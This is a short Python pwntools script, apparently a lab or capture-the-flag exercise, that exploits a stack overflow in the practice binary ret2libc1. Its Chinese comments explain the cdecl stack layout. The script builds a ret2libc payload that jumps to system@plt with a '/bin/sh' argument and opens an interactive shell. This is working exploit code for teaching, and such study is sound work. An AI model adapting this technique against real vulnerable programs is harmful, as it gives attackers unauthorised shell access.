#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
实验 2A - ret2libc1
靶机: ret2libc1 (i386, NX enabled, No PIE, No Canary, Partial RELRO)

背景: 二进制中没有 system("/bin/sh") 的完整调用序列 —— secure() 里确实调用了 system,
      但参数是 "shell!?"(0x804872b) 而不是 /bin/sh; 而 /bin/sh 字符串本身存在于 .rodata(0x8048720)。
      因此只需自己构造一次 system 的调用: 跳到 system@plt, 并在栈上摆好返回地址与参数。

关键: IA-32 的 cdecl 约定下, 参数在栈上。system 被 "ret" 进入时并不知道自己不是被 call 进来的,
      它仍然去读 [esp+4] 作为参数。所以 system@plt 后面必须先垫 4 字节"假返回地址",
      再接真正的参数 /bin/sh, 否则 system 会把 /bin/sh 的地址当成返回地址、把后面的内容当参数。
"""
from pwn import *

context(arch='i386', os='linux', log_level='debug')

system_plt = 0x08048460      # system@plt
binsh      = 0x08048720      # .rodata 中的 "/bin/sh"

payload  = b'A' * 112        # 0x6c + 4
payload += p32(system_plt)   # main 的返回地址 -> system
payload += p32(0xdeadbeef)   # system 的"假返回地址"(占位, system 返回后才会用到)
payload += p32(binsh)        # system 的参数 -> [esp+4]

assert b'\n' not in payload

print("[*] payload len =", len(payload))
hexdump(payload)

p = process('./ret2libc1')
p.sendline(payload)
p.interactive()
